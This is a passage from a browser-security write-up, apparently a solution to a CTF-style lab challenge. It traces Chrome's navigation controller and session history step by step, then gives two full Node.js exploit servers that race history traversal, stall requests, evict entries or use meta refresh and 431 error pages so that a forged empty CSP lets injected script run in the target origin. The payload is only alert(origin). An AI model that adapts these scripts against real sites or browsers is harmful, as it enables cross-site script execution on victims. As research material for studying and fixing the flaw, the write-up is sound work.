An important thing here: navigating `b` to `/hold` is not a local scheme anymore (it was before with `about:srcdoc`), so [`ComputeFinalPolicies`](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_policy_container_builder.cc;l=293-294) now takes the first branch to create the policy container. `b` now has an empty CSP as it is our attacker's page. The controller needs to record this entry in the list. Since this navigation is cross document, the policy container will be taken from the live document:

```c++
return rfh->policy_container_host()->policies().ClonePtr();
```

### Step 4: Traverse back

```js
// ctl iframe
history.go(-48)
```

That's the first real traversal. Remember: navigating a higher-up frame also traverses its subframe's history. Now we are going back to the first entry where the `b` iframe was at `about:srcdoc`. The same steps we discussed at the beginning will trigger here:

1. The controller will pick the target entry in a `pending_entry_` [variable](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=1640-1652). It will get the ID of that entry from `nav_entry_id`.
2. The controller walks to all frames that exist in the frame tree and decides if it will be moved or not; we are at entry 49 now.
   * The root FNE didn't get involved in this, so it won't be moved.
   * `ctl` has a shared document across those entries because of the 45 pushState calls it did; it's currently at `/ctl#p45`, and we're going back to `/ctl`. That's a same-document nav; it has the same DSN but different ISN, so a navigation will start. The controller doesn't choose a container for this, it use the same one the document has since this is a same-document nav, it will use `nav_entry_id` to update `last_committed_entry_index_` from 49 to 1 then chrome records the navigation details and the policy will be recorded using the [same-document path](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=5405-5408).
   * `a` has a shared document across the entries, but it didn't really navigate anywhere; it has the same ISN & DSN, so it won't be moved.
   * `b` has a shared document across the entries; the target entry is `about:srcdoc` and it's currently at `/hold`. That's a cross-document navigation, a new document will be build and it gets its container from `ComputeFinalPolicies`'s [second branch](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_policy_container_builder.cc;l=295-302) because it has a local scheme now and there are entries for that iframe. The `last_committed_entry_index_` wont be moved here because the first iframe committed first and already moved it which will make this condition `entry_index != last_committed_entry_index_` fail, so it will use the same `last_committed_entry_index_` the `ctl` iframe moved at `1` which is correct index. Controller records the navigation details, policy gets recorded using the [cross-document path](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=5427).

   > **Note**: Navigating to `about:srcdoc` is normally blocked by Chrome, there are [some conditions](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_request.cc;l=8132-8171) to make the navigation pass. In our case we navigate from `/hold` to `about:srcdoc` which is cross-document, but the stored initiator is the `a` iframe's origin, which is same origin with the `b` iframe's parent origin since `a` is parent of `b`, so it passes cause of case 4.
   
   > **Note**: If you questioning why the first iframe (ctl) committed first? It's because same-document navigation loads first before cross-document navigation. Its a Chrome order exist inside [NavigateToExistingPendingEntry:4034](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=4034-4047).

   * `c` has a shared document across the entries; the target entry is `/c?v=0` and it's currently at `/c?v=1`. That's a cross-document navigation. Since it doesn't use local scheme, it gets the container from `ComputeFinalPolicies`'s [first branch](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_policy_container_builder.cc;l=293-294). The controller records the navigation details.

Now we have this shape:

```hql
NavigationEntryImpl #1 history.length === 50
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl`
      FNE(a) `web:1337/?content=…`
        FNE(b) `about:srcdoc`
      FNE(c) `/c?v=0`
```

### Step 5: Restore the hash

```js
// ctl iframe
history.go(46)
```

We are going to an entry where the `b` iframe was at `about:srcdoc#x`; that's entry `#47`. The only frames that will move are `ctl` and `b` because they are the only ones that have different ISNs in this navigation. That will be a same-document navigation; containers are the same in that same document. `last_committed_entry_index_` will be moved to `47` and the controller records the navigation details.

Current shape:

```hql
NavigationEntryImpl #47 history.length === 50
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl#p45`
      FNE(a) `web:1337/?content=…`
        FNE(b) `about:srcdoc#x`
      FNE(c) `/c?v=0`
```

### Step 6: Stall `/hold`

```js
// ctl iframe
history.go(2)
```

Here the magic starts. We're going to navigate forward two more entries where iframe `b` was moved from `about:srcdoc#x` to `/hold`, and iframe `c` moved from `/c?v=0` to `/c?v=1`.

* `b`: Navigating from `about:srcdoc#x` to `/hold` is cross document, a network request will be sent to `/hold` here to build a new document, but the attacker will make that `/hold` request **stall**.
* `c`: Will navigate from `/c?v=0` to `/c?v=1`. That's a cross-document navigation; the controller will do its process, and it will move the `last_committed_entry_index_` var to the new entry `49`. The controller is now at `49` entry while iframe `b` didn't commit yet.

The controller thinks we are on `49` entry, where iframe `b` is at `/hold` (with the empty policy) and `c` is at `/c?v=1`. While in reality, iframe `b` is still at `about:srcdoc#x` because `/hold` never responded, which means the navigation didn't commit yet.

Controller sees:

```hql
NavigationEntryImpl #49 history.length === 50
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl#p45`
      FNE(a) `web:1337/?content=…`
        FNE(b) `/hold`
      FNE(c) `/c?v=1`
```

While we actually still have:

```hql
NavigationEntryImpl #49 history.length === 50
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl#p45`
      FNE(a) `web:1337/?content=…`
        FNE(b) `about:srcdoc#x`
      FNE(c) `/c?v=1`
```

### Step 7: Evict the target entry

```js
// ctl iframe
history.go(-48);
history.pushState(null, "", "#a");
history.pushState(null, "", "#b");
history.pushState(null, "", "#c");
```

We are going back to the first entry again. The iframes that will move are: 
- `ctl` => `/ctl` 
- `b` => `about:srcdoc`
- `c` => `/c?v=0`

The most important is the `b` iframe. Notice that [`history.go`](https://developer.mozilla.org/en-US/docs/Web/API/History/go) is an asynchronous method; it doesn't block other JS code. While we are going back to the first entry, we trigger 3 `pushState` calls at the same time in the `ctl` iframe. The tab already has its 50 entry limit occupied; those `pushState` jobs are to **overflow** that limit to make Chrome **evict the first (oldest) 3 entries** and add the other new ones.

The `b` iframe here is at `about:srcdoc#x` from step 6, but the controller still thinks it's at `/hold` with the empty CSP. For the navigation in this step, the controller will choose the target entry, add it to `pending_entry_`, then see if this iframe will navigate.

The controller will create the `new_item` and the `old_item` to compare between them, but the thing is..... the `old_item` is not `/hold`. `old_item` is resolved from `rfh->last_committed_frame_entry()` like we said before, which is the **current document** from the FNE, and the current document displayed now is `about:srcdoc#x` that we did when we navigated multiple iframes and made `c` commit first while the other didnt.

Iframe `b` is on `about:srcdoc#x` and the target entry is `about:srcdoc`, same DSN, different ISN, thats a same-document navigation. `CreateNavigationRequestFromEntry` creates the navigation request; no container is chosen here. Chrome will use the same container this document has, which is the victim one (`web:1337` one) that has the CSP, and the request will be dispatched.

Controller will get the `nav_entry_id` to update `last_committed_entry_index_`. By that time, the 3 `pushState` calls will already have triggered; the entry that `nav_entry_id` hold from that navigation request will be evicted. **This step will be skipped because `nav_entry_id` doesn't exist, `last_committed_entry_index_` won't be updated**.

> `history.go(-48)` will trigger first, in the middle of that, the `pushState` calls will trigger too to evict the target entry we trying to navigate to (race condition).  
  `history.pushState(null, "", "#c")` will be the last one to trigger, so `last_committed_entry_index_` will point to that entry which is different from the target entry we navigated to.

When the controller records the entry and the policy container. `last_committed_entry_index_` didn't move to that entry, instead its on the entry the last `pushState` made which is exactly the one we have in **step 6** cloned but with one slot replaced like we said in our example at the very beginning. The `pushState` calls are recorded first before the traversal's commit, it looks like this:

```hql
NavigationEntryImpl #49 history.length === 50
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl#c`
      FNE(a) `web:1337/?content=…`
        FNE(b) `/hold` (with empty policy. what the controller see, reality its `about:srcdoc#x`)
      FNE(c) `/c?v=1`
```

Now for recording the traversal’s commit the `b` iframe did, `AddOrUpdateFrameEntry()` gets the metadata (URL, origin....) from the live document displayed which is `about:srcdoc`, the navigation was same-document so the policy is recorded from the [same-document path](https://source.chromium.org/chromium/chromium/src/+/refs/tags/155.0.8038.0:content/browser/renderer_host/navigation_controller_impl.cc;l=5405-5408) using `GetLastCommittedEntry()` method which resolves to the entry above (`/hold` with empty policy), it will copy its policy (empty CSP) and update that entry with it. 

Now we have this shape:

```hql
NavigationEntryImpl #49 history.length === 50
  FNE(root) `web:1337/?content=…`
    FNE(ctl) `/ctl`
      FNE(a) `web:1337/?content=…`
        FNE(b) `about:srcdoc` (with `/hold` empty policy stored in the entry)
      FNE(c) `/c?v=0`
```

We forged an empty policy in the victim entry, but we need to call it.

```js
// ctl iframe
window.open("/decoy", "b")
history.back();
```

We navigate the iframe to a cross document then navigate back. When navigating back, a new document will be created with the forged policy!

![](/research/articles/ArticleNo0024/poc.gif)

### Final script

```js
const http = require("http");

const ORIGIN = "https://attacker.tld"
const TARGET = "https://not-just-another-xss.chall.lab.ctbb.show"

const target = content => `${TARGET}/?content=${encodeURIComponent(content)}`;
const escapeHtml = value => value
  .replace(/&/g, "&amp;")
  .replace(/"/g, "&quot;")
  .replace(/</g, "&lt;")
  .replace(/>/g, "&gt;");

const send = (res, body = "") => {
  res.writeHead(200, {
    "Content-Type": "text/html; charset=utf-8",
    "Cache-Control": "no-store",
  });
  res.end(body);
};

const payload = `<script>alert(origin)<\/script>`;

let hits = 0;

const routes = {
  "/ctl": (res) => {
    hits = 0;
    const inner = target(`<iframe name="b" srcdoc="${escapeHtml(payload)}"></iframe>`);

    send(res, `
<iframe name="a" src="${inner}"></iframe>
<iframe name="c" src="/c?v=0"></iframe>
<script>
const wait = ms => new Promise(resolve => setTimeout(resolve, ms));
const until = async test => {
  for (let i = 0; i < 150; i++) {
    try {
      if (test()) return;
    } catch {}
    await wait(20);
  }
  throw new Error("timeout");
};

(async () => {
  await until(() => frames.a.length === 1 && frames.c.location.pathname === "/c");
  const c0 = history.length - 1;

  for (let i = 1; history.length < 47; i++) {
    history.pushState(null, "", "#p" + i);
  }

  let length = history.length;
  window.open("about:srcdoc#x", "b");
  await until(() => history.length > length);
  const c1 = history.length - 1;

  length = history.length;
  window.open("/c?v=1", "c");
  await until(() => history.length > length);

  length = history.length;
  window.open("/hold", "b");
  await until(() => history.length > length);
  const b = history.length - 1;

  history.go(c0 - b);
  await until(() => location.hash === "" && frames.c.location.search === "?v=0");

  history.go(c1 - c0);
  await until(() => location.hash.startsWith("#p") && frames.c.location.search === "?v=0");

  history.go(b - c1);
  await until(() => frames.c.location.search === "?v=1");

  history.go(c0 - b);
  history.pushState(null, "", "#a");
  history.pushState(null, "", "#b");
  history.pushState(null, "", "#c");
  await until(() => location.hash === "");

  const frame = window.open("/decoy", "b");
  await until(() => frame.location.pathname === "/decoy");
  history.back();
})();
<\/script>`);
  },

  "/c": res => send(res),
  "/decoy": res => send(res),

  "/hold": (res) => {
    const delay = hits++ === 0 ? 0 : 6000;
    setTimeout(() => send(res), delay);
  },
};

http.createServer((req, res) => {
  const url = new URL(req.url, ORIGIN);
  const route = routes[url.pathname];
  if (!route) {
    res.writeHead(404);
    return res.end();
  }
  route(res, url.searchParams);
}).listen(8000, "0.0.0.0", () => console.log(`listening... ${ORIGIN}`));
```

## Extra: Bypassing `frame-src`

What if the CSP is stricter and has `frame-src 'none'`!? 
  
There is another way to get the same result without getting the empty policy from the attacker origin or evicting the session history.
You can use the fact that [431 error pages](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Status/431) have no headers (on most servers), and it will be same origin as the target.  
The `srcdoc=` iframe we have to inject is also still possible, because it is *always* allowed, regardless of the `frame-src` directive (only restricts `src=`).

Instead of using history eviction to make `nav_entry_id` invalid, you can use meta refresh instead. Chrome treats those navigations as renderer-initiated, and they have `nav_entry_id = 0`.

The final script then becomes as follows (This works on 144 version and above):

```js
const http = require("http");

const ORIGIN = "https://attacker.tld";
const TARGET = "https://not-just-another-xss.chall.lab.ctbb.show";

const target = content => `${TARGET}/?content=${encodeURIComponent(content)}`;
const escapeHtml = value => value
  .replace(/&/g, "&amp;")
  .replace(/"/g, "&quot;")
  .replace(/</g, "&lt;")
  .replace(/>/g, "&gt;");

const send = (res, body = "") => {
  res.writeHead(200, {
    "Content-Type": "text/html; charset=utf-8",
    "Cache-Control": "no-store",
  });
  res.end(body);
};

const payload = `<script>alert(origin)<\/script>`;

let hits = 0;

const routes = {
  "/ctl": (res) => {
    hits = 0;
    const inner = [
      `<meta http-equiv="refresh" content="2;url=about:srcdoc#x">`,
      payload,
    ].join("");

    const victim = [
      `<meta http-equiv="refresh" content="1;url=#x">`,
      `<iframe name="b" srcdoc="${escapeHtml(inner)}"></iframe>`,
    ].join("");

    send(res, `
<iframe name="ctl" srcdoc=""></iframe>
<script>
const wait = ms => new Promise(resolve => setTimeout(resolve, ms));
const until = async test => {
  for (let i = 0; i < 500; i++) {
    try {
      if (test()) return;
    } catch {}
    await wait(20);
  }
  throw new Error("timeout");
};

(async () => {
  history.replaceState(null, "", "#1");
  await wait(100);

  frames.ctl.document.body.innerHTML = '<iframe name="a" src="/c"></iframe>';
  await until(() => frames.ctl.frames.a.location.pathname === "/c");
  await wait(300);

  const length = history.length;
  frames.ctl.frames.a.location = ${JSON.stringify(target(victim))};
  await until(() => history.length > length);
  await wait(80);

  history.pushState(null, "", "#2");
  addEventListener("popstate", () => setTimeout(async () => {
    frames.ctl.frames.a.frames.b.location = ${JSON.stringify(TARGET + "/decoy")};
    await wait(450);
    history.back();
  }, 2350), { once: true });

  history.go(-2);
})().catch();
<\/script>`);
  },

  "/c": (res) => {
    const delay = hits++ === 0 ? 0 : 4000;
    setTimeout(() => send(
      res,
      `<iframe name="b" src="${ORIGIN}/hold"></iframe>`
    ), delay);
  },

  "/decoy": res => send(res),

  "/hold": (res) => {
    res.writeHead(302, {
      "Location": `${TARGET}/?${"A".repeat(20000)}`,
      "Cache-Control": "no-store",
    });
    res.end();
  },
};

http.createServer((req, res) => {
  const url = new URL(req.url, ORIGIN);
  const route = routes[url.pathname];
  if (!route) {
    res.writeHead(404);
    return res.end();
  }
  route(res, url.searchParams);
}).listen(8000, "0.0.0.0", () => console.log(`listening... ${ORIGIN}`));
```
